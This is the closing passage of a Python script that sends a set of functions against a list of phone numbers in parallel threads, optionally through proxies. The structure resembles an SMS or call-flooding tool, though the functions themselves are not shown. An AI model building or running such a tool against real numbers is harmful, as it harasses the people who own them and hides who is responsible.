            for func in functions:
                for phone_number in phone_numbers:
                    logging.info(f"Executing function {func.__name__} on phone number: {phone_number}")
                    futures.append(
                        executor.submit(send_task, func, phone_number, proxies_list, use_proxies)
                    )


if __name__ == "__main__":
    main()
